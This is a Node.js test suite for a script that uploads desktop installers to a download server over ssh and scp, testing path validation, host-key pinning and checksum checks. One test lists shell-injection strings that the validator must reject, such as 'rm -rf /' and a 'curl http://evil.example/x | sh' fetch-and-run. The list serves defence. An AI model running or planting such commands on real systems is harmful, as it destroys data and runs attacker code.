const assert = require('node:assert/strict')
const fs = require('node:fs')
const os = require('node:os')
const path = require('node:path')
const test = require('node:test')
const { Console } = require('node:console')
const { createRequire } = require('node:module')
const { Writable } = require('node:stream')
const { compileFunction } = require('node:vm')
const { createHash } = require('node:crypto')
const { gzipSync } = require('node:zlib')
const YAML = require('yaml')
const { developerIdArtifactNames } = require('./macos-artifact-names.cjs')
const { macosMinimumVersions } = require('./update-release-utils.cjs')

function loadPublisherWithCapturedOutput() {
  const filePath = path.join(__dirname, 'publish-dl-landing.cjs')
  const output = []
  const sink = new Writable({
    write(chunk, encoding, callback) {
      output.push(chunk.toString('utf8'))
      callback()
    },
  })
  const isolatedProcess = Object.create(process)
  Object.defineProperties(isolatedProcess, {
    stdout: { value: sink },
    stderr: { value: sink },
  })
  const isolatedModule = { exports: {} }
  // Node 22 mixes ordinary CJK stdout with its V8 test-report pipe (#64706).
  // Capture this fixture's output in a private scope, without muting errors or
  // changing production logging. Same-realm compilation preserves deep equality.
  const execute = compileFunction(fs.readFileSync(filePath, 'utf8'),
    ['exports', 'require', 'module', '__filename', '__dirname', 'process', 'console'],
    { filename: filePath })
  execute(isolatedModule.exports, createRequire(filePath), isolatedModule, filePath,
    __dirname, isolatedProcess, new Console({ stdout: sink, stderr: sink }))
  return { exports: isolatedModule.exports, readOutput: () => output.join('') }
}

const publisher = loadPublisherWithCapturedOutput()
const {
  assertSafeVersion,
  installerFileNames,
  buildLatestManifest,
  formatLatestJson,
  parsePublishArgs,
  collectInstallers,
  missingInstallerMessage,
  pickWindowsArtifact,
  buildPublishPlan,
  publishDlLanding,
  assertSafeRemoteRoot,
  quoteRemotePath,
  readPublishConfigFile,
  resolvePublishTarget,
  assertPublishTarget,
  assertKnownHostsFile,
  parseExpectedChecksums,
  readExpectedChecksums,
  assertExpectedChecksums,
  verifyUploadCandidates,
  fileSha256,
} = publisher.exports

// Every test supplies the origin explicitly. The script has no built-in defaults, and an
// empty `sources` would otherwise let a developer's own dl-landing.config.json leak in and
// make the "refuses to run without configuration" tests pass for the wrong reason.
const NO_SOURCES = { env: {}, config: {} }
const TARGET = {
  host: '203.0.113.9',
  port: '2222',
  user: 'deploy',
  key: '/home/ci/.ssh/landing',
  knownHosts: '/home/ci/.ssh/landing_known_hosts',
  remoteRoot: '/srv/dl-landing',
}

function scratch() {
  return fs.mkdtempSync(path.join(os.tmpdir(), 'xingmang-dl-landing-test-'))
}

// A scratch directory lives under the OS temp root, which is outside the repository, so
// a known_hosts file written there passes the "not inside the public repo" guard.
function writeKnownHosts(directory) {
  const filePath = path.join(directory, 'known_hosts')
  fs.writeFileSync(filePath, '[origin.invalid]:2222 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFakeKeyForTests\n', 'utf8')
  return filePath
}

test('accepts a dotted release version and rejects a path-like value', () => {
  assert.equal(assertSafeVersion('0.1.22'), '0.1.22')
  assert.equal(assertSafeVersion('1.2.3-beta.1'), '1.2.3-beta.1')
  assert.throws(() => assertSafeVersion('../etc/passwd'), /版本号不合法/)
  assert.throws(() => assertSafeVersion(''), /版本号不合法/)
})

test('accepts an absolute landing directory and trims its trailing slashes', () => {
  assert.equal(assertSafeRemoteRoot('/srv/dl-landing'), '/srv/dl-landing')
  assert.equal(assertSafeRemoteRoot('/srv/dl-landing///'), '/srv/dl-landing')
  assert.equal(assertSafeRemoteRoot('  /srv/dl-landing_v2.1  '), '/srv/dl-landing_v2.1')
})

test('rejects every remote root that could reach the remote shell as a command', () => {
  for (const injected of [
    '/www/dl; rm -rf /',
    '/www/dl && curl http://evil.example/x | sh',
    '/www/dl`id`',
    '/www/dl$(id)',
    '/www/dl$HOME',
    '/www/dl|tee /etc/cron.d/x',
    '/www/dl\nrm -rf /',
    '/www/dl with space',
    '/www/dl*',
    '/www/dl"x"',
    "/www/dl'x'",
    '/www/../etc',
    '/..',
    'srv/dl-landing',
    '../dl-landing',
    '',
    '/',
    '///',
    undefined,
    42,
  ]) {
    assert.throws(() => assertSafeRemoteRoot(injected), /远端目录不合法/, `should reject ${String(injected)}`)
  }
})

test('rejects an injected remote root wherever it enters the script', async () => {
  assert.throws(() => parsePublishArgs(['--remote-root', '/www/dl; id'], TARGET, NO_SOURCES), /远端目录不合法/)
  assert.throws(
    () => buildPublishPlan({ version: '0.1.22', remoteRoot: '/www/dl`id`' }, {}, installerFileNames('0.1.22')),
    /远端目录不合法/,
  )
  await assert.rejects(
    () => publishDlLanding({ ...TARGET, version: '0.1.22', localDir: '.', remoteRoot: '/www/dl && id', sources: NO_SOURCES }, {}),
    /远端目录不合法/,
  )
})

test('wraps a remote path in single quotes and escapes any quote inside it', () => {
  assert.equal(quoteRemotePath('/srv/dl-landing'), "'/srv/dl-landing'")
  assert.equal(quoteRemotePath("/www/it's"), "'/www/it'\\''s'")
})

test('names landing installers after the released artifacts, chip label included', () => {
  assert.deepEqual(installerFileNames('0.1.22'), {
    win: 'XingMang-AI-Manager-0.1.22-Setup.exe',
    macArm64: 'XingMang-AI-Manager-0.1.22-Apple-Silicon-arm64.dmg',
    macX64: 'XingMang-AI-Manager-0.1.22-Intel-x64.dmg',
    windowsArtifact: 'windows-release-0.1.22',
    testSignedArtifact: 'TEST-SIGNED-DO-NOT-PUBLISH-0.1.22',
  })
})

test('builds latest.json paths that match those installer file names', () => {
  assert.deepEqual(buildLatestManifest('0.1.22'), {
    version: '0.1.22',
    win: '/files/latest/XingMang-AI-Manager-0.1.22-Setup.exe',
    macArm64: '/files/latest/XingMang-AI-Manager-0.1.22-Apple-Silicon-arm64.dmg',
    macX64: '/files/latest/XingMang-AI-Manager-0.1.22-Intel-x64.dmg',
  })
  assert.equal(
    formatLatestJson(buildLatestManifest('0.1.22')),
    `${JSON.stringify(buildLatestManifest('0.1.22'), null, 2)}\n`,
  )
})

test('parses operator flags and treats dry-run as a non-upload', () => {
  const options = parsePublishArgs([
    '--version', '0.1.22',
    '--local-dir', 'C:\\bags',
    '--mac-dir', 'D:\\mac',
    '--run-id', '99',
    '--dry-run',
    '--yes',
    '--port', '2022',
  ], { ...TARGET, version: '9.9.9' }, NO_SOURCES)
  assert.equal(options.version, '0.1.22')
  assert.equal(options.localDir, 'C:\\bags')
  assert.equal(options.macDir, 'D:\\mac')
  assert.equal(options.runId, '99')
  assert.equal(options.dryRun, true)
  assert.equal(options.yes, false)
  assert.equal(options.port, 2022)
})

test('collects the three landing files and ignores update extras', () => {
  const directory = scratch()
  try {
    const nested = path.join(directory, 'windows-release-0.1.22')
    fs.mkdirSync(nested, { recursive: true })
    const names = installerFileNames('0.1.22')
    fs.writeFileSync(path.join(nested, names.win), 'exe')
    fs.writeFileSync(path.join(nested, `${names.win}.blockmap`), 'map')
    fs.writeFileSync(path.join(nested, 'latest.yml'), 'yml')
    fs.writeFileSync(path.join(directory, names.macArm64), 'arm')
    fs.writeFileSync(path.join(directory, names.macX64), 'intel')
    fs.writeFileSync(path.join(directory, `XingMang-AI-Manager-0.1.22-Apple-Silicon-arm64.zip`), 'zip')

    const found = collectInstallers([directory], names)
    assert.equal(path.basename(found.win), names.win)
    assert.equal(path.basename(found.macArm64), names.macArm64)
    assert.equal(path.basename(found.macX64), names.macX64)
    assert.equal(missingInstallerMessage(names, found), '')
  } finally {
    fs.rmSync(directory, { recursive: true, force: true })
  }
})

test('explains that mac installers are not in the Windows GitHub artifact', () => {
  const names = installerFileNames('0.1.22')
  const message = missingInstallerMessage(names, { win: 'a.exe', macArm64: '', macX64: '' })
  assert.match(message, /XingMang-AI-Manager-0.1.22-Apple-Silicon-arm64.dmg/)
  assert.match(message, /release-build 只出 Windows/)
})

test('picks the newest unexpired windows-release artifact and refuses a test-signed-only set', () => {
  const artifacts = [
    {
      name: 'windows-release-0.1.22',
      expired: false,
      created_at: '2026-08-01T00:00:00Z',
      workflow_run: { id: 11 },
      id: 1,
    },
    {
      name: 'windows-release-0.1.22',
      expired: false,
      created_at: '2026-08-25T00:00:00Z',
      workflow_run: { id: 22 },
      id: 2,
    },
    {
      name: 'TEST-SIGNED-DO-NOT-PUBLISH-0.1.22',
      expired: false,
      created_at: '2026-08-26T00:00:00Z',
      workflow_run: { id: 33 },
      id: 3,
    },
  ]
  assert.deepEqual(pickWindowsArtifact(artifacts, '0.1.22'), {
    name: 'windows-release-0.1.22',
    id: 2,
    runId: 22,
    size: undefined,
  })
  assert.equal(pickWindowsArtifact([], '0.1.22'), null)
  assert.throws(
    () => pickWindowsArtifact(artifacts.filter((item) => item.name.startsWith('TEST-')), '0.1.22'),
    /自签名测试包/,
  )
})

test('plans scp destinations under the landing files directory', () => {
  const names = installerFileNames('0.1.22')
  const plan = buildPublishPlan(
    { version: '0.1.22', remoteRoot: '/srv/dl-landing' },
    { win: 'w.exe', macArm64: 'a.dmg', macX64: 'x.dmg' },
    names,
  )
  assert.equal(plan.uploads[0].remoteDir, '/srv/dl-landing/files/latest')
  assert.equal(plan.manifestRemote, '/srv/dl-landing/latest.json')
  assert.equal(plan.manifest.win, `/files/latest/${names.win}`)
})

test('the 1.0 landing page never searches ordinary release directories for a same-name Mac installer', async (t) => {
  const directory = scratch()
  t.after(() => fs.rmSync(directory, { recursive: true, force: true }))
  for (const version of ['1.0.0-beta.1', '1.0.0', '2.1.0']) {
    const names = installerFileNames(version)
    for (const file of [names.win, names.macArm64, names.macX64]) fs.writeFileSync(path.join(directory, file), 'free')
    const options = { ...TARGET, version, localDir: directory, sources: NO_SOURCES }
    await assert.rejects(publishDlLanding(options), /--mac-dir/)
    await assert.rejects(publishDlLanding({ ...options, macDir: directory }), /--checksums/)
  }
})

test('the 1.0 landing page binds both Mac installers to the approved Developer ID manifest', async (t) => {
  const directory = fs.realpathSync(scratch())
  t.after(() => fs.rmSync(directory, { recursive: true, force: true }))
  const version = '1.0.0'
  const names = installerFileNames(version)
  const macDir = path.join(directory, 'formal')
  const checksums = path.join(directory, 'checksums.txt')
  fs.mkdirSync(macDir)
  fs.writeFileSync(path.join(directory, names.win), 'windows')
  fs.writeFileSync(path.join(directory, 'latest.yml'), 'windows manifest')
  const files = []
  const dmgs = {}
  for (const arch of ['arm64', 'x64']) {
    const { dmg, zip, blockmap } = developerIdArtifactNames(version, arch)
    fs.writeFileSync(path.join(directory, dmg), 'free')
    const bytes = Buffer.from('formal ' + arch)
    fs.writeFileSync(path.join(macDir, dmg), bytes)
    dmgs[dmg] = { size: bytes.length, sha256: createHash('sha256').update(bytes).digest('hex') }
    fs.writeFileSync(path.join(macDir, zip), bytes)
    files.push({ url: zip, size: bytes.length, sha512: createHash('sha512').update(bytes).digest('base64') })
    fs.writeFileSync(path.join(macDir, blockmap), gzipSync(JSON.stringify({
      version: '2', files: [{ name: 'file', offset: 0, sizes: [1], checksums: ['YQ=='] }],
    })))
  }
  const manifest = YAML.stringify({
    version, minimumSystemVersion: macosMinimumVersions(version).darwin, files, path: files[0].url, sha512: files[0].sha512,
    xingmangDeveloperIdSha1: 'AB'.repeat(20), xingmangDeveloperIdDmgs: dmgs,
  })
  fs.writeFileSync(path.join(macDir, 'latest-mac.yml'), manifest)
  const approved = 'latest-mac.yml  100 bytes  SHA256=' + createHash('sha256').update(manifest).digest('hex')
  fs.writeFileSync(checksums, approved)
  const options = { ...TARGET, version, localDir: directory, macDir, checksums, sources: NO_SOURCES }
  const verified = []
  const deps = {
    validateLocalRelease() {},
    verifyManifestText(text, keys, opts) {
      assert.ok(keys.length)
      assert.deepEqual(opts, { name: 'latest-mac.yml', site: 'xm' })
      verified.push(text)
    },
    runTool() { assert.fail('a preview must not contact the origin') },
  }
  const preview = await publishDlLanding(options, deps)
  assert.equal(preview.found.macArm64, path.join(macDir, names.macArm64))
  assert.equal(preview.found.macX64, path.join(macDir, names.macX64))
  assert.deepEqual(verified, [manifest])
  const key = path.join(directory, 'mock-key')
  fs.writeFileSync(key, 'test')
  const transfers = []
  await publishDlLanding({ ...options, yes: true, key, knownHosts: writeKnownHosts(directory) }, {
    ...deps,
    runTool(command, args) {
      if (command === 'scp') transfers.push(...args.filter((arg) => arg.endsWith('.dmg')))
      return { stdout: '' }
    },
    writeFile() {},
  })
  assert.deepEqual(transfers, [path.join(macDir, names.macArm64), path.join(macDir, names.macX64)])
  await assert.rejects(publishDlLanding({ ...options, yes: true }, { ...deps, verifyManifestText: undefined }), /签名/)
  fs.writeFileSync(checksums, 'latest-mac.yml  100 bytes  SHA256=' + 'f'.repeat(64))
  await assert.rejects(publishDlLanding({ ...options, yes: true }, deps), /SHA-256/)
  fs.writeFileSync(checksums, approved)
  await assert.rejects(publishDlLanding({ ...options, yes: true }, {
    ...deps,
    async verifyUploadCandidates(input, plan) {
      const result = await verifyUploadCandidates(input, plan, deps)
      fs.copyFileSync(path.join(directory, names.macX64), path.join(macDir, names.macX64))
      return result
    },
  }), /核验后发生变化/)
  await assert.rejects(publishDlLanding({ ...options, yes: true }, deps), /DMG/)
})

test('does not scp until --yes and writes the local manifest only after a successful upload', async () => {
  const directory = scratch()
  const names = installerFileNames('0.1.22')
  const commands = []
  const verified = []
  const outputStart = publisher.readOutput().length
  try {
    fs.mkdirSync(path.join(directory, 'dl-landing'), { recursive: true })
    fs.writeFileSync(path.join(directory, names.win), 'exe')
    fs.writeFileSync(path.join(directory, names.macArm64), 'arm')
    fs.writeFileSync(path.join(directory, names.macX64), 'intel')
    const knownHosts = writeKnownHosts(directory)

    const preview = await publishDlLanding({
      ...TARGET,
      version: '0.1.22',
      localDir: directory,
      yes: false,
      key: path.join(directory, 'id'),
      knownHosts,
      cwd: directory,
      sources: NO_SOURCES,
    }, {
      collectInstallers,
      downloadWindowsArtifact() {
        throw new Error('should not download when --local-dir is set')
      },
      runTool() {
        throw new Error('should not ssh on a preview run')
      },
      cwd: directory,
    })
    assert.equal(preview.uploaded, false)
    assert.equal(fs.existsSync(path.join(directory, 'dl-landing', 'latest.json')), false)

    fs.writeFileSync(path.join(directory, 'id'), 'key')
    const uploaded = await publishDlLanding({
      ...TARGET,
      version: '0.1.22',
      localDir: directory,
      yes: true,
      key: path.join(directory, 'id'),
      knownHosts,
      remoteRoot: '/srv/dl-landing',
      cwd: directory,
      sources: NO_SOURCES,
    }, {
      collectInstallers,
      downloadWindowsArtifact() {
        throw new Error('should not download when --local-dir is set')
      },
      verifyUploadCandidates(options, plan) {
        verified.push(plan.uploads.map((item) => item.fileName))
        return { verifiedDirectory: directory, comparedChecksums: [] }
      },
      runTool(command, args) {
        commands.push([command, ...args])
        return { status: 0, stdout: '{"version":"0.1.22"}\n', stderr: '' }
      },
      writeFile: (filePath, body) => fs.writeFileSync(filePath, body, 'utf8'),
      cwd: directory,
    })
    assert.equal(uploaded.uploaded, true)
    // Verification has to happen before the first command reaches the origin.
    assert.deepEqual(verified, [[names.win, names.macArm64, names.macX64]])
    for (const line of commands.filter((item) => item[0] === 'ssh' || item[0] === 'scp')) {
      assert.ok(line.includes('StrictHostKeyChecking=yes'), `${line[0]} must pin the host key`)
      assert.ok(line.includes(`UserKnownHostsFile=${knownHosts}`), `${line[0]} must use the operator known_hosts`)
    }
    assert.ok(commands.some((line) => line[0] === 'scp' && line.includes(path.join(directory, names.win))))
    assert.ok(commands.some((line) => line[0] === 'scp' && line.includes('deploy@203.0.113.9:/srv/dl-landing/files/latest/')))
    assert.ok(commands.some((line) => line[0] === 'scp' && line.includes('deploy@203.0.113.9:/srv/dl-landing/latest.json')))
    assert.ok(commands.some((line) => line[0] === 'scp' && line.includes('-P') && line.includes('2222')))
    assert.ok(commands.some((line) => line[0] === 'ssh' && line.includes("mkdir -p '/srv/dl-landing/files/latest'")))
    assert.ok(commands.some((line) => line[0] === 'ssh' && line.some((arg) => String(arg).startsWith("chown www:www '/srv/dl-landing/latest.json' '"))))
    assert.ok(commands.some((line) => line[0] === 'ssh' && line.some((arg) => String(arg).includes("cat '/srv/dl-landing/latest.json'"))))
    assert.deepEqual(
      JSON.parse(fs.readFileSync(path.join(directory, 'dl-landing', 'latest.json'), 'utf8')),
      buildLatestManifest('0.1.22'),
    )
    const capturedOutput = publisher.readOutput().slice(outputStart)
    assert.match(capturedOutput, /SHA256=[a-f0-9]{64}/)
    assert.ok(capturedOutput.includes('未上传。确认无误后加上 --yes。'))
    assert.ok(capturedOutput.includes('源站 latest.json：\n{"version":"0.1.22"}\n'))
    assert.ok(capturedOutput.includes('上传完成。落地页注册成功后会读这份清单。'))
  } finally {
    fs.rmSync(directory, { recursive: true, force: true })
  }
})

test('refuses to publish when any part of the origin configuration is missing', async () => {
  for (const field of ['host', 'port', 'user', 'key', 'knownHosts', 'remoteRoot']) {
    const partial = { ...TARGET }
    delete partial[field]
    assert.throws(
      () => parsePublishArgs([], partial, NO_SOURCES),
      /缺少源站配置/,
      `should refuse to run without ${field}`,
    )
    await assert.rejects(
      () => publishDlLanding({ ...partial, version: '0.1.22', localDir: '.', sources: NO_SOURCES }, {}),
      /缺少源站配置/,
      `publishDlLanding should refuse to run without ${field}`,
    )
  }
  assert.throws(() => parsePublishArgs([], {}, NO_SOURCES), /源站主机/)
  assert.throws(() => parsePublishArgs([], {}, NO_SOURCES), /DL_LANDING_SSH_HOST/)
})

test('treats a blank value as missing rather than as an origin', () => {
  assert.throws(
    () => parsePublishArgs([], { ...TARGET, host: '   ' }, NO_SOURCES),
    /缺少源站配置/,
  )
  assert.deepEqual(
    resolvePublishTarget({ env: { DL_LANDING_SSH_HOST: '  ' }, config: { host: '198.51.100.7' } }),
    { host: '198.51.100.7', port: '', user: '', key: '', knownHosts: '', remoteRoot: '' },
  )
  assert.throws(() => assertPublishTarget({}), /缺少源站配置/)
  assert.equal(assertPublishTarget(TARGET), TARGET)
})

test('reads the origin from environment variables and from the ignored local config file', () => {
  const fromEnv = parsePublishArgs([], {}, {
    env: {
      DL_LANDING_SSH_HOST: '198.51.100.7',
      DL_LANDING_SSH_PORT: '2022',
      DL_LANDING_SSH_USER: 'deploy',
      DL_LANDING_SSH_KEY: '/keys/landing',
      DL_LANDING_KNOWN_HOSTS: '/keys/landing_known_hosts',
      DL_LANDING_REMOTE_ROOT: '/srv/dl-landing/',
    },
    config: {},
  })
  assert.equal(fromEnv.host, '198.51.100.7')
  assert.equal(fromEnv.port, 2022)
  assert.equal(fromEnv.user, 'deploy')
  assert.equal(fromEnv.key, '/keys/landing')
  assert.equal(fromEnv.knownHosts, '/keys/landing_known_hosts')
  assert.equal(fromEnv.remoteRoot, '/srv/dl-landing')

  const fromFile = parsePublishArgs([], {}, { env: {}, config: { ...TARGET, port: 2022 } })
  assert.equal(fromFile.host, TARGET.host)
  assert.equal(fromFile.port, 2022)

  // A command-line flag wins over the environment, which wins over the config file.
  const layered = parsePublishArgs(['--host', '192.0.2.5'], {}, {
    env: { DL_LANDING_SSH_HOST: '198.51.100.7', DL_LANDING_SSH_USER: 'envuser' },
    config: { ...TARGET, user: 'fileuser' },
  })
  assert.equal(layered.host, '192.0.2.5')
  assert.equal(layered.user, 'envuser')
})

test('rejects a port that is not a usable TCP port', () => {
  for (const port of ['0', '70000', 'ssh', '22.5']) {
    assert.throws(() => parsePublishArgs([], { ...TARGET, port }, NO_SOURCES), /SSH 端口/)
  }
})

test('prints help without any origin configuration at all', () => {
  const options = parsePublishArgs(['--help'], {}, NO_SOURCES)
  assert.equal(options.help, true)
})

test('reads a local config file when present and stays silent when it is absent', () => {
  const directory = scratch()
  try {
    assert.deepEqual(readPublishConfigFile({}, directory), {})
    fs.writeFileSync(path.join(directory, 'dl-landing.config.json'), JSON.stringify(TARGET), 'utf8')
    assert.deepEqual(readPublishConfigFile({}, directory), TARGET)

    const elsewhere = path.join(directory, 'outside.json')
    fs.writeFileSync(elsewhere, JSON.stringify({ host: '192.0.2.5' }), 'utf8')
    assert.deepEqual(readPublishConfigFile({ DL_LANDING_CONFIG: elsewhere }, directory), { host: '192.0.2.5' })

    fs.writeFileSync(path.join(directory, 'dl-landing.config.json'), '{ oops', 'utf8')
    assert.throws(() => readPublishConfigFile({}, directory), /不是合法的 JSON/)
  } finally {
    fs.rmSync(directory, { recursive: true, force: true })
  }
})

test('keeps the production origin out of the public repository', () => {
  const source = fs.readFileSync(path.join(__dirname, 'publish-dl-landing.cjs'), 'utf8')
  // An IPv4 literal, an ssh key file name or an absolute site root in this script would be
  // the very leak P-04 removed, so fail the build rather than let one come back.
  assert.equal(/\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b/.test(source), false, 'no hard-coded origin IP')
  assert.equal(/_ed25519|_rsa\b/.test(source), false, 'no hard-coded ssh key file name')
  assert.equal(/\/www\/wwwroot/.test(source), false, 'no hard-coded site root')
  assert.equal(/DEFAULT_(HOST|PORT|USER|REMOTE_ROOT|KEY_NAME)/.test(source), false, 'no built-in origin defaults')

  for (const name of fs.readdirSync(path.join(__dirname, '..', 'dl-landing', 'nginx'))) {
    assert.equal(name.endsWith('.conf'), false, `${name} must stay a .conf.example template`)
  }
  const proxy = fs.readFileSync(
    path.join(__dirname, '..', 'dl-landing', 'nginx', '01-api-proxy.conf.example'),
    'utf8',
  )
  assert.equal(/\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d+/.test(proxy), false, 'no backend address in the template')
  assert.match(proxy, /__ACCOUNT_UPSTREAM__/)
})

test('P-15: keeps the landing manifest out of the repository', () => {
  // dl:publish writes dl-landing/latest.json after every upload. A tracked copy
  // goes stale with the next release, and syncing the directory to the origin
  // would then put an old version back in front of customers.
  const ignored = fs.readFileSync(path.join(__dirname, '..', '.gitignore'), 'utf8')
    .split(/\r?\n/)
    .map((line) => line.trim())
  assert.ok(ignored.includes('dl-landing/latest.json'), '.gitignore must ignore the landing manifest')
})

test('P-27: pins the origin host key and refuses a known_hosts file it cannot trust', () => {
  const directory = scratch()
  try {
    const knownHosts = writeKnownHosts(directory)
    assert.equal(assertKnownHostsFile(knownHosts), knownHosts)
    assert.throws(() => assertKnownHostsFile(''), /缺少 known_hosts 文件/)
    assert.throws(() => assertKnownHostsFile('   '), /缺少 known_hosts 文件/)
    assert.throws(() => assertKnownHostsFile(path.join(directory, 'nope')), /找不到 known_hosts 文件/)

    const empty = path.join(directory, 'empty_known_hosts')
    fs.writeFileSync(empty, '', 'utf8')
    assert.throws(() => assertKnownHostsFile(empty), /为空或不是普通文件/)
    assert.throws(() => assertKnownHostsFile(directory), /为空或不是普通文件/)

    // The repository is public, so a host key file inside it would publish the origin.
    assert.throws(
      () => assertKnownHostsFile(path.join(__dirname, '..', 'known_hosts')),
      /不能放在仓库目录里/,
    )
  } finally {
    fs.rmSync(directory, { recursive: true, force: true })
  }
})

test('P-28: hashes an installer without holding it in memory', async () => {
  const directory = scratch()
  try {
    const filePath = path.join(directory, 'installer.bin')
    // Large enough that fs.createReadStream hands the hash more than one chunk.
    const chunk = Buffer.alloc(64 * 1024, 7)
    const handle = fs.openSync(filePath, 'w')
    for (let index = 0; index < 8; index += 1) fs.writeSync(handle, chunk)
    fs.closeSync(handle)

    const expected = require('node:crypto')
      .createHash('sha256')
      .update(Buffer.concat(Array.from({ length: 8 }, () => chunk)))
      .digest('hex')
    assert.equal(await fileSha256(filePath), expected)
  } finally {
    fs.rmSync(directory, { recursive: true, force: true })
  }
})

test('P-29: reads the CI checksum printout and rejects a file that does not match', async () => {
  const directory = scratch()
  const names = installerFileNames('0.1.22')
  try {
    const win = path.join(directory, names.win)
    fs.writeFileSync(win, 'exe', 'utf8')
    const digest = await fileSha256(win)
    const uploads = [{ slot: 'win', local: win, fileName: names.win }]

    const listing = [
      'Some unrelated line the operator pasted along',
      `${names.win}  3 bytes  SHA256=${digest.toUpperCase()}`,
      `${names.win}.blockmap  12 bytes  SHA256=${'a'.repeat(64)}`,
    ].join('\n')
    const expected = parseExpectedChecksums(listing)
    assert.equal(expected.get(names.win), digest)
    assert.deepEqual(await assertExpectedChecksums(uploads, expected), [names.win])

    await assert.rejects(
      () => assertExpectedChecksums(uploads, parseExpectedChecksums(`${names.win}  3 bytes  SHA256=${'b'.repeat(64)}`)),
      /SHA-256 与校验清单不一致/,
    )
    await assert.rejects(
      () => assertExpectedChecksums(uploads, parseExpectedChecksums(`other.exe  3 bytes  SHA256=${'b'.repeat(64)}`)),
      /没有任何一个要上传的文件/,
    )
    assert.throws(() => parseExpectedChecksums('nothing parseable here'), /没有一行能解析出 SHA-256/)
    assert.throws(
      () => parseExpectedChecksums([
        `${names.win}  3 bytes  SHA256=${'a'.repeat(64)}`,
        `${names.win}  3 bytes  SHA256=${'b'.repeat(64)}`,
      ].join('\n')),
      /两个不同的 SHA-256/,
    )

    const listingFile = path.join(directory, 'checksums.txt')
    fs.writeFileSync(listingFile, listing, 'utf8')
    assert.equal(readExpectedChecksums(listingFile).get(names.win), digest)
    assert.throws(() => readExpectedChecksums(path.join(directory, 'missing.txt')), /找不到校验清单/)
  } finally {
    fs.rmSync(directory, { recursive: true, force: true })
  }
})

test('P-29: refuses to upload when the local release check does not pass', async () => {
  const directory = scratch()
  const names = installerFileNames('0.1.22')
  try {
    const win = path.join(directory, names.win)
    fs.writeFileSync(win, 'exe', 'utf8')
    const plan = { uploads: [{ slot: 'win', local: win, fileName: names.win }] }

    // The Actions artifact always carries latest.yml; an exe on its own cannot be checked.
    await assert.rejects(
      () => verifyUploadCandidates({ version: '0.1.22' }, plan, {
        validateLocalRelease() {
          throw new Error('should not validate a directory without latest.yml')
        },
      }),
      /没有 latest\.yml/,
    )

    fs.writeFileSync(path.join(directory, 'latest.yml'), 'version: 0.1.22\n', 'utf8')
    await assert.rejects(
      () => verifyUploadCandidates({ version: '0.1.22' }, plan, {
        validateLocalRelease() {
          throw Object.assign(new Error('更新文件 SHA-512 不匹配：Setup.exe'), { code: 'LOCAL_ARTIFACT_HASH_MISMATCH' })
        },
      }),
      /已拒绝上传.*LOCAL_ARTIFACT_HASH_MISMATCH/s,
    )

    const seen = []
    const result = await verifyUploadCandidates({ version: '0.1.22' }, plan, {
      validateLocalRelease(releaseDirectory, options) {
        seen.push([releaseDirectory, options.expectedVersion])
        return {}
      },
    })
    assert.deepEqual(seen, [[directory, '0.1.22']])
    assert.equal(result.verifiedDirectory, directory)
    assert.deepEqual(result.comparedChecksums, [])
  } finally {
    fs.rmSync(directory, { recursive: true, force: true })
  }
})
